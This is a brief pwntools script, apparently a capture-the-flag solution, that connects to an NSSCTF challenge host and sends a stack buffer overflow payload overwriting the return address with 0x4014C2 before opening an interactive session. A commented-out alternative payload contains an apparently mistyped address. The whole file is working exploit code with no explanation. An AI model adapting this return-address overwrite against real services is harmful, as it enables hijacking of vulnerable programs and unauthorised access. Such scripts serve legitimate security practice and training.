from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '29921')
# action	.text	00000000004014BA	0000001A	00000008		R	.	.	.	.	.	B	.	.	.
# payload = flat(b'a' * (0x40 + 8), p64(0x40101a), p64(0x40114BA))
payload = flat(b'a' * (0x40 + 8), p64(0x4014C2))
p.sendline(payload)
p.interactive()